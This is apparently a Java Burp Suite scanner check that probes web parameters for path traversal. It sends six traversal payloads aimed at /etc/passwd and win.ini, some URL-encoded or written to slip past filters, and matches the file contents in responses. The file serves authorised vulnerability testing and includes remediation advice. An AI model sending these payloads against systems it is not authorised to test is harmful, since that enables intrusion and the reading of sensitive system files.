package com.offensia.burp.checks;

import burp.api.montoya.http.message.HttpRequestResponse;
import burp.api.montoya.scanner.audit.issues.AuditIssueSeverity;

import java.util.List;
import java.util.regex.Pattern;

/** Path traversal: read a canonical file and detect its signature in the response. */
public class PathTraversalCheck extends AbstractInBandCheck {
    private static final Pattern PASSWD = Pattern.compile("root:.*?:0:0:", Pattern.DOTALL);
    private static final Pattern WIN_INI = Pattern.compile("\\[(?:fonts|extensions|mci extensions)\\]", Pattern.CASE_INSENSITIVE);

    @Override
    public String checkName() {
        return "OffensIA path traversal";
    }

    @Override
    protected List<String> payloads(String baseValue) {
        return List.of(
                "../../../../../../../../etc/passwd",
                "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
                "....//....//....//....//etc/passwd",
                "/etc/passwd",
                "..\\..\\..\\..\\..\\..\\windows\\win.ini",
                "..%5c..%5c..%5c..%5cwindows%5cwin.ini");
    }

    @Override
    protected String detect(HttpRequestResponse rr, String payload) {
        String body = body(rr);
        if (PASSWD.matcher(body).find()) {
            return "The payload `" + payload + "` returned the contents of `/etc/passwd`, confirming path traversal / "
                    + "local file read.";
        }
        if (WIN_INI.matcher(body).find()) {
            return "The payload `" + payload + "` returned the contents of `win.ini`, confirming path traversal / "
                    + "local file read on Windows.";
        }
        return null;
    }

    @Override
    protected String issueName() {
        return "Path traversal (local file read)";
    }

    @Override
    protected String remediation() {
        return "Resolve and canonicalise paths against an allow-listed base directory; reject traversal sequences.";
    }

    @Override
    protected AuditIssueSeverity severity() {
        return AuditIssueSeverity.HIGH;
    }
}
